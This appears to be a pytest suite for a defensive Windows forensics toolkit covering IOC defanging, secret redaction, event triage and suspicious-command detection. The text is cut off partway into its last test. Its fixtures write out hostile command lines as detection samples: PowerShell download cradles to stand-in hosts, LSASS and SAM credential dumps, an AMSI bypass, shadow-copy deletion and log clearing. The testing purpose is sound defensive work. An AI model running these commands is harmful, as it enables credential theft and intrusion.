"""Zero-network unit tests for windows-forensics-toolkit."""

import json
import py_compile
import subprocess
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from event_auditor import clamp_event_limit
from file_defanger import defang_indicator, extract_iocs, refang_indicator, sanitize_forensic_text
from process_sentinel import analyze_command_line, clamp_process_limit
from system_hardening import evaluate_defense_posture


def test_all_modules_compile_cleanly():
    py_files = sorted(ROOT.glob("*.py"))
    assert len(py_files) >= 5
    for py_file in py_files:
        py_compile.compile(str(py_file), doraise=True)


def test_defang_and_refang_roundtrip():
    raw = "Check http://malicious.example.com/drop.exe or evil@phish.org"
    defanged = defang_indicator(raw)
    assert "hxxp://" in defanged
    assert "[.]" in defanged
    assert "[at]" in defanged
    assert refang_indicator(defanged) == raw


def test_defang_handles_mixed_case_schemes_and_ipv4():
    mixed = "Download from Http://Evil.Example.COM/a and Https://203.0.113.5/p"
    defanged = defang_indicator(mixed)
    assert "hxxp://Evil[.]Example[.]COM/a" in defanged
    assert "hxxps://203[.]0[.]113[.]5/p" in defanged

    ipv4 = "http://192.168.1.1/login"
    defanged_ip = defang_indicator(ipv4)
    assert defanged_ip == "hxxp://192[.]168[.]1[.]1/login"
    assert refang_indicator(defanged_ip) == ipv4

    sub = "ftp://cdn.sub-evil.example-host.org/payload"
    defanged_sub = defang_indicator(sub)
    assert defanged_sub == "fxp://cdn[.]sub-evil[.]example-host[.]org/payload"
    assert refang_indicator(defanged_sub) == sub


def test_extract_iocs_defangs_and_deduplicates():
    sha = "a" * 64
    blob = (
        f"Alert: https://bad.example.org/x hit 198.51.100.77 and 198.51.100.77 "
        f"from phish@evil.net hash {sha.upper()}"
    )
    iocs = extract_iocs(blob, defang=True)
    assert iocs["urls"] == ["hxxps://bad[.]example[.]org/x"]
    assert iocs["ipv4"] == ["198[.]51[.]100[.]77"]
    assert iocs["emails"] == ["phish[at]evil[.]net"]
    assert iocs["sha256"] == [sha]


def test_sanitize_forensic_text_scrubs_secrets_and_public_ips_only():
    raw = (
        "curl https://admin:SuperSecret1@198.51.100.42/api "
        "password=MyPass99 token:Tok123 local=192.168.1.50 loopback=127.0.0.1"
    )
    clean = sanitize_forensic_text(raw, redact_public_ips=True)
    assert "SuperSecret1" not in clean
    assert "MyPass99" not in clean
    assert "Tok123" not in clean
    assert "198.51.100.42" not in clean
    assert "[REDACTED-IP]" in clean
    assert "192.168.1.50" in clean
    assert "127.0.0.1" in clean


def test_process_sentinel_detects_lolbins_and_encoded_powershell():
    flagged, reasons = analyze_command_line(
        "powershell.exe -ExecutionPolicy Bypass -Enc SQBFAFgA"
    )
    assert flagged is True
    assert "encoded_powershell" in reasons
    assert "execution_policy_bypass" in reasons

    lol_flagged, lol_reasons = analyze_command_line(
        "certutil.exe -urlcache -split -f http://evil.test/a.bin"
    )
    assert lol_flagged is True
    assert "lolbin_abuse" in lol_reasons

    safe_flagged, safe_reasons = analyze_command_line(r"C:\Windows\System32\notepad.exe notes.txt")
    assert safe_flagged is False
    assert safe_reasons == []


def test_limit_clamping_prevents_injection_and_out_of_range():
    assert clamp_process_limit(-5) == 1
    assert clamp_process_limit(9999) == 500
    assert clamp_process_limit("10; calc.exe") == 15  # type: ignore[arg-type]
    assert clamp_event_limit(0) == 1
    assert clamp_event_limit(5000) == 200
    assert clamp_event_limit("bad") == 10  # type: ignore[arg-type]


def test_evaluate_defense_posture_rejects_truthy_unknown_strings():
    unknown_state = {
        "AntivirusEnabled": "Unknown",
        "RealTimeProtection": "Unknown",
        "SignatureAgeDays": "Unknown",
        "FirewallDomain": False,
        "FirewallPrivate": False,
        "FirewallPublic": False,
    }
    res = evaluate_defense_posture(unknown_state)
    assert res["defender_active"] is False
    assert res["firewall_all_active"] is False
    assert res["hardening_score"] == 0

    healthy = {
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "SignatureAgeDays": 1,
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
    }
    res_ok = evaluate_defense_posture(healthy)
    assert res_ok["defender_active"] is True
    assert res_ok["firewall_all_active"] is True
    assert res_ok["hardening_score"] == 100


def test_cli_defang_refang_and_extract_iocs_json():
    res = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--defang", "Https://test.example.com", "--json"],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert res.returncode == 0
    data = json.loads(res.stdout)
    assert data["defanged"] == "hxxps://test[.]example[.]com"

    res_ioc = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--extract-iocs", "Visit http://a.b.com from 198.51.100.9"],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert res_ioc.returncode == 0
    ioc_data = json.loads(res_ioc.stdout)
    assert "hxxp://a[.]b[.]com" in ioc_data["urls"]
    assert "198[.]51[.]100[.]9" in ioc_data["ipv4"]


def test_cli_extract_file_and_out_report(tmp_path):
    log_file = tmp_path / "incident.log"
    out_file = tmp_path / "iocs.json"
    log_file.write_text("Alert: http://evil.example.org/dropper from 203.0.113.55\n", encoding="utf-8")
    res = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--extract-file", str(log_file), "--out", str(out_file)],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert res.returncode == 0
    assert out_file.is_file()
    saved = json.loads(out_file.read_text(encoding="utf-8"))
    assert "hxxp://evil[.]example[.]org/dropper" in saved["urls"]
    assert "203[.]0[.]113[.]55" in saved["ipv4"]


def test_decode_encoded_powershell_and_cli_analyze_cmd():
    import base64
    from process_sentinel import decode_encoded_powershell

    raw_ps = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.88/stage.ps1')"
    b64_ps = base64.b64encode(raw_ps.encode("utf-16-le")).decode("ascii")
    cmd = f'powershell.exe -NoP -w hidden -EncodedCommand {b64_ps}'

    decoded = decode_encoded_powershell(cmd)
    assert decoded is not None
    assert "DownloadString" in decoded
    assert "198.51.100.88" not in decoded
    assert "[REDACTED-IP]" in decoded

    flagged, reasons = analyze_command_line(r"regsvr32.exe /s /n /u /i:http://evil.test/s.sct scrobj.dll")
    assert flagged is True
    assert "script_proxy_lolbin" in reasons

    res = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--analyze-cmd", cmd],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert res.returncode == 0
    payload = json.loads(res.stdout)
    assert payload["flagged"] is True
    assert "encoded_powershell" in payload["reasons"]
    assert "hidden_window" in payload["reasons"]
    assert "[REDACTED-IP]" in (payload["decoded_payload"] or "")


def test_event_auditor_ir_triage_and_cli_analyze_events(tmp_path):
    import base64
    from event_auditor import analyze_security_events

    raw_ps = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.77/svc.ps1')"
    b64_ps = base64.b64encode(raw_ps.encode("utf-16-le")).decode("ascii")
    records = [
        {"Id": 1102, "TimeCreated": "2026-12-06 06:00:00", "Message": "The audit log was cleared."},
        {"Id": 4732, "TimeCreated": "2026-12-06 06:01:00", "Message": "Member added to Administrators"},
        {
            "EventID": 7045,
            "TimeCreated": "2026-12-06 06:02:00",
            "ServiceFileName": f"powershell.exe -NoP -Enc {b64_ps}",
        },
    ] + [
        {
            "Id": 4625,
            "TimeCreated": f"2026-12-06 06:03:0{i}",
            "Message": f"Failed logon from 203.0.113.10 targeting local host 192.168.1.25",
        }
        for i in range(5)
    ]

    report = analyze_security_events(records, brute_force_threshold=5)
    assert report["total_events"] == 8
    assert report["failed_logon_count"] == 5
    assert report["severity_counts"]["CRITICAL"] == 1
    assert any("Brute-Force Logon Spike Detected" in a["title"] for a in report["alerts"])

    svc_alert = next(a for a in report["alerts"] if a["event_id"] == 7045)
    assert svc_alert["severity"] == "HIGH"
    assert "[REDACTED-IP]" in (svc_alert.get("decoded_payload") or "")
    assert "198.51.100.77" not in (svc_alert.get("decoded_payload") or "")

    logon_alert = next(a for a in report["alerts"] if a["event_id"] == 4625 and "Failed logon" in a["message"])
    assert "203.0.113.10" not in logon_alert["message"]
    assert "[REDACTED-IP]" in logon_alert["message"]
    assert "192.168.1.25" in logon_alert["message"]

    events_file = tmp_path / "events.json"
    out_file = tmp_path / "triage.json"
    events_file.write_text(json.dumps(records), encoding="utf-8")
    res = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--analyze-events", str(events_file), "--out", str(out_file)],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert res.returncode == 0
    saved = json.loads(out_file.read_text(encoding="utf-8"))
    assert saved["failed_logon_count"] == 5
    assert saved["severity_counts"]["CRITICAL"] == 1


def test_recursive_encoded_powershell_lolbin_and_hardening_recommendations():
    import base64

    hidden_stage = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.77/run.ps1')"
    b64 = base64.b64encode(hidden_stage.encode("utf-16-le")).decode("ascii")
    flagged, reasons = analyze_command_line(f"powershell.exe -enc {b64}")
    assert flagged is True
    assert "encoded_powershell" in reasons
    assert "decoded:download_cradle" in reasons
    assert "decoded:dynamic_eval" in reasons

    lol_flag, lol_reasons = analyze_command_line("forfiles.exe /p c:\\windows\\system32 /m notepad.exe /c calc.exe")
    assert lol_flag is True
    assert "execution_lolbin_wrapper" in lol_reasons

    bad_posture = evaluate_defense_posture({"AntivirusEnabled": False, "FirewallPublic": True})
    assert bad_posture["hardening_grade"] == "F"
    assert len(bad_posture["recommendations"]) >= 2

    good_posture = evaluate_defense_posture({
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "SignatureAgeDays": 0,
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
    })
    assert good_posture["hardening_grade"] == "A"
    assert good_posture["recommendations"] == []


def test_modern_secret_user_path_redaction_and_ioc_url_scrub():
    raw = (
        r"C:\Users\abdelrahman\Desktop\note.txt & C:\Users\Public\stage.ps1 "
        "https://ghp_secretToken123456@github.com/org/repo "
        "https://example.com/user@domain.com "
        "Authorization: Bearer bearerSecret999 "
        "sk-ant-api03-abcdef1234567890 gsk_abcdef1234567890 pplx-abcdef1234567890 "
        "nvapi-1234567890abcdef AQ.Abcdef1234567890abcd SG.Abcdef1234567890.xyz "
        "AIzaSyAbcdef123456789012345678 AKIAIOSFODNN7EXAMPLE"
    )
    cleaned = sanitize_forensic_text(raw, redact_public_ips=True)
    assert r"C:\Users\[REDACTED-USER]\Desktop\note.txt" in cleaned
    assert r"C:\Users\Public\stage.ps1" in cleaned
    assert "abdelrahman" not in cleaned
    assert "https://[REDACTED]@github.com/org/repo" in cleaned
    assert "https://example.com/user@domain.com" in cleaned
    assert "ghp_secretToken123456" not in cleaned
    assert "bearerSecret999" not in cleaned
    assert "sk-ant-api03-abcdef1234567890" not in cleaned
    assert "gsk_abcdef1234567890" not in cleaned
    assert "pplx-abcdef1234567890" not in cleaned
    assert "nvapi-1234567890abcdef" not in cleaned
    assert "AQ.Abcdef1234567890abcd" not in cleaned
    assert "SG.Abcdef1234567890.xyz" not in cleaned
    assert "AIzaSyAbcdef123456789012345678" not in cleaned
    assert "AKIAIOSFODNN7EXAMPLE" not in cleaned

    iocs = extract_iocs("Visit https://admin:Pass99@evil.example.org/login", defang=True)
    assert iocs["urls"] == ["hxxps://[REDACTED][at]evil[.]example[.]org/login"]
    assert "Pass99" not in iocs["urls"][0]


def test_nested_ps_persistence_uac_and_markdown_export(tmp_path):
    import base64

    inner = "irm http://198.51.100.77/drop.ps1; schtasks /create /tn Updater /tr C:\\ProgramData\\up.exe"
    inner_b64 = base64.b64encode(inner.encode("utf-16-le")).decode("ascii")
    outer = f"pwsh.exe -NoP -Enc {inner_b64}"
    outer_b64 = base64.b64encode(outer.encode("utf-16-le")).decode("ascii")
    cmd = f"powershell.exe -Enc {outer_b64}"

    flagged, reasons = analyze_command_line(cmd)
    assert flagged is True
    assert "decoded:download_cradle" in reasons
    assert "decoded:persistence_command" in reasons
    assert "decoded:suspicious_staging_path" in reasons

    optional_warn = evaluate_defense_posture({
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "SignatureAgeDays": 1,
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
        "UacEnabled": False,
        "ControlledFolderAccess": False,
    })
    assert optional_warn["hardening_score"] == 100
    assert any("UAC" in rec for rec in optional_warn["recommendations"])
    assert any("Controlled Folder Access" in rec for rec in optional_warn["recommendations"])

    md_out = tmp_path / "nested" / "ir_report.md"
    res = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--analyze-cmd", cmd, "--out", str(md_out)],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert res.returncode == 0
    assert md_out.is_file()
    md_text = md_out.read_text(encoding="utf-8")
    assert "# Command Line Forensic Analysis" in md_text
    assert "[REDACTED-IP]" in md_text
    assert "198.51.100.77" not in md_text


def test_ipv6_phishing_schemes_defender_tamper_and_honest_defense_failure():
    from system_hardening import audit_host_defense

    # 1. Public IPv6 + IPv4-mapped IPv6 redacted, local IPv6/timestamps preserved, idempotent user paths
    raw = (
        r"10:12:45 src=2001:4860:4860::8888 mapped=::ffff:203.0.113.9 "
        r"loop=::1 lan=fe80::1 ula=fd12:3456:789a::1 "
        r"--api-key=secretCli99 Authorization: Basic dXNlcjpwYXNz "
        r"path=C:\Users\abdelrahman\Desktop\case.txt pub=C:\Users\Public\ok.txt"
    )
    once = sanitize_forensic_text(raw, redact_public_ips=True)
    twice = sanitize_forensic_text(once, redact_public_ips=True)
    assert once == twice
    assert "10:12:45" in once
    assert "2001:4860:4860::8888" not in once
    assert "::ffff:203.0.113.9" not in once
    assert "[REDACTED-IP]" in once
    assert "::1" in once
    assert "fe80::1" in once
    assert "fd12:3456:789a::1" in once
    assert "secretCli99" not in once
    assert "dXNlcjpwYXNz" not in once
    assert r"C:\Users\[REDACTED-USER]\Desktop\case.txt" in once
    assert r"C:\Users\Public\ok.txt" in once

    # 2. Windows phishing scheme defang/refang
    msix = "Install ms-appinstaller://?source=https://evil.example/app.appinstaller"
    defanged = defang_indicator(msix)
    assert "ms-appinstaller[://]" in defanged
    assert "hxxps://evil[.]example" in defanged
    assert refang_indicator(defanged) == msix

    # 3. Defender tamper / shadow-copy deletion & modern LOLBin loaders
    tamper_flagged, tamper_reasons = analyze_command_line("vssadmin.exe delete shadows /all /quiet")
    assert tamper_flagged is True
    assert "defender_tamper" in tamper_reasons

    loader_flagged, loader_reasons = analyze_command_line("conhost.exe --headless ms-appinstaller://bad.site/x")
    assert loader_flagged is True
    assert "lolbin_script_loader" in loader_reasons

    # 4. Honest failure / unavailable posture instead of bogus Grade F
    def failing_runner(*_args, **_kwargs):
        raise RuntimeError("telemetry disabled on 203.0.113.5")

    failed = audit_host_defense(runner=failing_runner)
    assert failed["audit_status"] == "unavailable"
    assert failed["hardening_grade"] == "UNKNOWN"
    assert failed["hardening_score"] is None
    assert "[REDACTED-IP]" in failed["error"]
    assert "203.0.113.5" not in failed["error"]


def test_deobfuscation_caret_and_backtick_cmd_analysis():
    from process_sentinel import normalize_obfuscated_command

    caret_cmd = r"cmd.exe /c p^o^w^e^r^s^h^e^l^l -e^p b^y^p^a^s^s i`e`x"
    norm = normalize_obfuscated_command(caret_cmd)
    assert "powershell -ep bypass iex" in norm

    flagged, reasons = analyze_command_line(caret_cmd)
    assert flagged is True
    assert "obfuscated:execution_policy_bypass" in reasons
    assert "obfuscated:dynamic_eval" in reasons


def test_persistence_triage_and_honest_unavailable_state():
    import base64
    from process_sentinel import audit_persistence_records, scan_startup_persistence

    raw_ps = "Invoke-WebRequest http://198.51.100.77/update.ps1 -OutFile C:\\Users\\sampleuser\\AppData\\Local\\Temp\\u.ps1"
    b64 = base64.b64encode(raw_ps.encode("utf-16-le")).decode("ascii")

    entries = [
        {
            "Name": "SafeTray",
            "Location": r"HKLM:\Software\Microsoft\Windows\CurrentVersion\Run",
            "Command": r'"C:\Program Files\Vendor\tray.exe" --minimized',
            "SignatureStatus": "Valid",
        },
        {
            "Name": "UpdaterTask",
            "Location": r"Task:\Custom\Updater",
            "Command": rf"C:\Users\Public\runner.exe -EncodedCommand {b64}",
            "SignatureStatus": "Unsigned",
        },
    ]

    res = audit_persistence_records(entries)
    assert res["total_entries"] == 2
    assert res["flagged_count"] == 1
    top = res["entries"][0]
    assert top["Name"] == "UpdaterTask"
    assert top["Flagged"] is True
    assert top["Severity"] == "HIGH"
    assert "encoded_powershell" in top["Reasons"]
    assert "suspicious_staging_path" in top["Reasons"]
    assert "untrusted_signature:unsigned" in top["Reasons"]
    assert "198.51.100.77" not in top["DecodedPayload"]
    assert "[REDACTED-IP]" in top["DecodedPayload"]
    assert r"C:\Users\[REDACTED-USER]" in top["DecodedPayload"]

    # Honest unavailable state if live runner throws
    unavailable = scan_startup_persistence(runner=lambda *a, **kw: (_ for _ in ()).throw(RuntimeError("Access denied from 203.0.113.11")))
    assert unavailable["audit_status"] == "unavailable"
    assert "[REDACTED-IP]" in unavailable["error"]
    assert "203.0.113.11" not in unavailable["error"]


def test_cli_analyze_persistence_markdown_and_forward_slash_privacy(tmp_path):
    clean = sanitize_forensic_text("C:/Users/abdelrahman/notes.log public=C:/Users/Public/readme.md 2001:4860:4860::8844")
    assert "C:/Users/[REDACTED-USER]/notes.log" in clean
    assert "C:/Users/Public/readme.md" in clean
    assert "2001:4860:4860::8844" not in clean
    assert "[REDACTED-IP]" in clean

    dump = tmp_path / "autoruns.json"
    out_md = tmp_path / "persistence.md"
    dump.write_text(
        json.dumps([
            {
                "Name": "EvilRun",
                "Location": r"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
                "Command": r"mshta.exe https://198.51.100.50/stage.hta",
            }
        ]),
        encoding="utf-8",
    )
    res = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--analyze-persistence", str(dump), "--markdown", "--out", str(out_md)],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert res.returncode == 0
    assert out_md.is_file()
    md = out_md.read_text(encoding="utf-8")
    assert "## Startup & Scheduled Task Persistence" in md
    assert "EvilRun" in md
    assert "[REDACTED-IP]" in md
    assert "198.51.100.50" not in md


def test_defanger_proxy_auth_quoted_kv_prose_and_all_users():
    sample = (
        'Proxy-Authorization: Basic dXNlcjpwYXNz '
        'Authorization: rawtok123 '
        'password="qSec!" "client_secret": "sec_12345" X-Api-Key: k_9988 '
        'gho_testtoken1234 github_pat_1234567890abcd '
        'Basic docs explain Token bucket limits '
        r'C:\Users\All Users\Shared\cfg.ini and C:\Users\abdelrahman\Desktop\a.txt'
    )
    out = sanitize_forensic_text(sample, redact_public_ips=True)
    assert "Proxy-Authorization: Basic [REDACTED]" in out
    assert "dXNlcjpwYXNz" not in out
    assert "Authorization: [REDACTED]" in out
    assert "rawtok123" not in out
    assert 'password="[REDACTED]"' in out
    assert "qSec!" not in out
    assert '"client_secret": "[REDACTED]"' in out
    assert "sec_12345" not in out
    assert "X-Api-Key: [REDACTED]" in out
    assert "k_9988" not in out
    assert "gho_testtoken1234" not in out
    assert "github_pat_1234567890abcd" not in out
    assert "Basic docs explain Token bucket limits" in out
    assert r"C:\Users\All Users\Shared\cfg.ini" in out
    assert r"C:\Users\[REDACTED-USER]\Desktop\a.txt" in out
    assert "abdelrahman" not in out
    # Idempotency check
    assert sanitize_forensic_text(out, redact_public_ips=True) == out


def test_lsass_credential_dump_detection_and_event_escalation():
    from process_sentinel import analyze_command_line, audit_persistence_records
    from event_auditor import analyze_security_events

    f1, r1 = analyze_command_line(r"procdump64.exe -accepteula -ma lsass.exe C:\Users\Public\lsass.dmp")
    assert f1 is True
    assert "lsass_credential_dump" in r1

    f2, r2 = analyze_command_line(r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 640 C:\Temp\m.dmp full")
    assert f2 is True
    assert "lsass_credential_dump" in r2

    res = audit_persistence_records([
        {"Name": "NormalLSASS", "Location": r"Task:\Test", "Command": r"C:\Windows\System32\lsass.exe", "SignatureStatus": "Valid"},
        {"Name": "DumpTask", "Location": r"Task:\Bad", "Command": r"reg save HKLM\SAM C:\Users\Public\sam.hiv"},
    ])
    by_name = {e["Name"]: e for e in res["entries"]}
    assert by_name["NormalLSASS"]["Flagged"] is False
    assert by_name["DumpTask"]["Flagged"] is True
    assert by_name["DumpTask"]["Severity"] == "HIGH"
    assert "lsass_credential_dump" in by_name["DumpTask"]["Reasons"]

    ev = analyze_security_events([
        {"Id": 4688, "TimeCreated": "2026-12-06T12:00:00Z", "Message": "New Process: procdump.exe -ma lsass.exe out.dmp"}
    ])
    assert ev["severity_counts"]["HIGH"] == 1
    assert "lsass_credential_dump" in ev["alerts"][0]["cmd_indicators"]


def test_hardening_lsass_ppl_and_wdigest_advisories():
    from system_hardening import audit_host_defense, evaluate_defense_posture

    weak = evaluate_defense_posture({
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "SignatureAgeDays": 0,
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
        "UacEnabled": True,
        "ControlledFolderAccess": True,
        "LsaRunAsPPL": False,
        "WDigestUseLogonCredential": 1,
    })
    joined_weak = "\n".join(weak["recommendations"])
    assert "RunAsPPL=1" in joined_weak
    assert "UseLogonCredential=0" in joined_weak

    hardened = evaluate_defense_posture({
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "SignatureAgeDays": 0,
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
        "UacEnabled": True,
        "ControlledFolderAccess": True,
        "LsaRunAsPPL": True,
        "WDigestUseLogonCredential": 0,
    })
    joined_hardened = "\n".join(hardened["recommendations"])
    assert "RunAsPPL=1" not in joined_hardened
    assert "UseLogonCredential=0" not in joined_hardened

    mock_json = json.dumps({
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "SignatureAgeDays": 0,
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
        "UacEnabled": True,
        "ControlledFolderAccess": True,
        "LsaRunAsPPL": False,
        "WDigestUseLogonCredential": 1,
    })
    audited = audit_host_defense(runner=lambda *a, **kw: mock_json)
    assert audited["audit_status"] == "ok"
    assert any("RunAsPPL=1" in r for r in audited["recommendations"])
    assert any("UseLogonCredential=0" in r for r in audited["recommendations"])


def test_cycle199_privacy_wmi_defender_events_and_tamper_hardening(tmp_path):
    from file_defanger import is_local_ip, sanitize_forensic_text
    from process_sentinel import analyze_command_line, audit_persistence_records
    from event_auditor import analyze_security_events, audit_event_file
    from system_hardening import audit_host_defense, evaluate_defense_posture

    assert is_local_ip("0.0.0.0") is True
    assert is_local_ip("::") is True
    raw = (
        "linux=/home/abdelrahman/.ssh/id_rsa bind=0.0.0.0 bind6=:: peer=198.51.100.77 "
        "refresh_token=rt_val secret_key=skey_val "
        "sk-live-AbCdEf123456 gsk_AbCdEf123456 pplx-AbCdEf123456 AIzaAbCdEf1234567890"
    )
    once = sanitize_forensic_text(raw, redact_public_ips=True)
    assert once == sanitize_forensic_text(once, redact_public_ips=True)
    assert "/home/[REDACTED-USER]/.ssh/id_rsa" in once
    assert "0.0.0.0" in once and "::" in once
    assert "[REDACTED-IP]" in once
    for leaked in ("abdelrahman", "198.51.100.77", "rt_val", "skey_val", "sk-live-AbCdEf123456", "gsk_AbCdEf123456", "pplx-AbCdEf123456", "AIzaAbCdEf1234567890"):
        assert leaked not in once

    f_wmi, r_wmi = analyze_command_line("powershell New-CimInstance __EventFilter CommandLineEventConsumer")
    assert f_wmi is True and "wmi_persistence" in r_wmi
    f_tamper, r_tamper = analyze_command_line("wevtutil cl Security & netsh advfirewall set allprofiles state off")
    assert f_tamper is True and "defender_tamper" in r_tamper
    f_ntds, r_ntds = analyze_command_line("ntdsutil.exe 'ac i ntds' 'ifm' 'create full C:\\Temp\\ntds'")
    assert f_ntds is True and "lsass_credential_dump" in r_ntds

    pers = audit_persistence_records([
        {"Name": "EvilWmi", "Location": "WMI", "Command": "New-CimInstance __FilterToConsumerBinding"},
    ])
    assert pers["entries"][0]["Severity"] == "HIGH"

    ev_report = analyze_security_events([
        {"Id": 5001, "Message": "Defender real-time protection disabled"},
        {"Id": 1116, "Message": "Detected threat Trojan:Win32/Test"},
        {"Id": 4728, "Message": "User added to Domain Admins"},
    ])
    assert ev_report["severity_counts"]["CRITICAL"] == 1
    assert ev_report["severity_counts"]["HIGH"] == 2

    ev_file = tmp_path / "ir_events.json"
    ev_file.write_text(json.dumps([{"Id": 5001, "Message": "Disabled"}]), encoding="utf-8")
    loaded = audit_event_file(str(ev_file))
    assert "abdelrahman" not in loaded["source_file"].lower()
    assert "[REDACTED-USER]" in loaded["source_file"] or "Users" not in loaded["source_file"]

    posture = evaluate_defense_posture({
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "SignatureAgeDays": 0,
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
        "TamperProtection": False,
        "PowerShellScriptBlockLogging": False,
    })
    joined_recs = "\n".join(posture["recommendations"])
    assert "IsTamperProtected" in joined_recs
    assert "4104" in joined_recs

    mock_json = json.dumps({
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "TamperProtection": False,
        "PowerShellScriptBlockLogging": False,
        "SignatureAgeDays": 0,
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
    })
    audited_new = audit_host_defense(runner=lambda *a, **kw: mock_json)
    assert any("IsTamperProtected" in r for r in audited_new["recommendations"])


def test_cycle218_smb_searchms_defang_obfuscated_enc_amsi_markdown_and_event_merge(tmp_path, monkeypatch):
    import base64
    import main
    from event_auditor import audit_system_events
    from file_defanger import defang_indicator, extract_iocs, refang_indicator, sanitize_forensic_text
    from process_sentinel import analyze_command_line, audit_persistence_file, decode_encoded_powershell
    from system_hardening import audit_host_defense

    # 1. file_defanger: search-ms / smb / javascript defang+refang, smb IOC extraction, semicolon user path, 12+ AQ/SG tokens
    phish = "Open search-ms:displayname=Docs&crumb=location:\\\\evil.example\\share or smb://user:Pass1@198.51.100.9/c$"
    defanged = defang_indicator(phish)
    assert "search-ms[:]" in defanged
    assert "smb[://]" in defanged
    assert refang_indicator(defanged) == phish
    iocs = extract_iocs("smb://alice:Secret9@198.51.100.9/share/payload.exe", defang=True)
    assert iocs["urls"] == ["smb[://][REDACTED][at]198[.]51[.]100[.]9/share/payload[.]exe"]

    semi = sanitize_forensic_text(r"path=C:\Users\abdelrahman;next=ok AQ.AbCdEf123456 SG.AbCdEf123456")
    assert semi == r"path=C:\Users\[REDACTED-USER];next=ok [REDACTED] [REDACTED]"

    # 2. process_sentinel: obfuscated -e^n^c decode, ordinal comsvcs #24 dump, AMSI bypass, forward-slash staging & source_file
    b64_cmd = base64.b64encode("Write-Host 'stage'".encode("utf-16-le")).decode("ascii")
    assert "Write-Host 'stage'" in (decode_encoded_powershell(f"powershell -e^n^c {b64_cmd}") or "")
    f_ord, r_ord = analyze_command_line(r"rundll32.exe comsvcs.dll,#24 612 C:/Windows/Temp/out.dmp full")
    assert f_ord is True
    assert "lsass_credential_dump" in r_ord
    assert "suspicious_staging_path" in r_ord
    f_amsi, r_amsi = analyze_command_line("powershell [Ref].Assembly.GetType('AmsiUtils') amsiInitFailed")
    assert f_amsi is True and "amsi_bypass" in r_amsi

    pers_file = tmp_path / "pers_abdelrahman.json"
    pers_file.write_text(json.dumps([{"Name": "T1", "Location": "Run", "Command": "notepad.exe"}]), encoding="utf-8")
    loaded_pers = audit_persistence_file(str(pers_file))
    assert "source_file" in loaded_pers

    # 3. system_hardening: Smb1Enabled=True advisory & invalid timeout fallback
    smb_json = json.dumps({
        "AntivirusEnabled": True,
        "RealTimeProtection": True,
        "SignatureAgeDays": 0,
        "FirewallDomain": True,
        "FirewallPrivate": True,
        "FirewallPublic": True,
        "Smb1Enabled": True,
    })
    smb_audit = audit_host_defense(timeout="bad", runner=lambda *a, **kw: smb_json)
    assert smb_audit["audit_status"] == "ok"
    assert any("SMBv1" in r for r in smb_audit["recommendations"])

    # 4. event_auditor: audit_system_events merges ir_events AND failed_logons rather than dropping failed_logons
    import event_auditor
    monkeypatch.setattr(
        event_auditor,
        "get_critical_ir_events",
        lambda **_kw: [{"Id": 7045, "TimeCreated": "2026-12-07 09:00:00", "Message": "Service created"}],
    )
    monkeypatch.setattr(
        event_auditor,
        "get_recent_failed_logons",
        lambda _m: [{"Id": 4625, "TimeCreated": f"2026-12-07 09:00:0{i}", "Message": f"Logon fail #{i}"} for i in range(5)],
    )
    sys_ev = audit_system_events()
    assert sys_ev["recent_failed_logons_count"] == 5
    assert sys_ev["ir_triage"]["failed_logon_count"] == 5
    assert any("Brute-Force Logon Spike" in a["title"] for a in sys_ev["ir_triage"]["alerts"])
    monkeypatch.undo()

    # 5. main.py: Markdown injection/code-fence defense + redacted CLI stderr paths
    md = main.format_forensic_markdown(
        "Title\n# Injected",
        {
            "flagged": True,
            "reasons": ["bad`reason\n# H1"],
            "command_line": "cmd\n## Inject",
            "decoded_payload": "echo hi\n```\n# EscapedFence",
            "iocs": {},
        },
    )
    assert "\n# Injected" not in md
    assert "\n## Inject" not in md
    assert "\n# H1" not in md
    assert "'''\n# EscapedFence" in md

    err_proc = subprocess.run(
        [sys.executable, str(ROOT / "main.py"), "--analyze-events", r"C:\Users\abdelrahman\missing_events.json"],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert err_proc.returncode == 1
    assert "abdelrahman" not in err_proc.stderr
    assert "[REDACTED-USER]" in err_proc.stderr


def test_cycle246_privacy_oid_ec_bom_ir_events_4719_4722_4756_and_utf8_json(tmp_path):
    import base64
    from event_auditor import audit_event_file
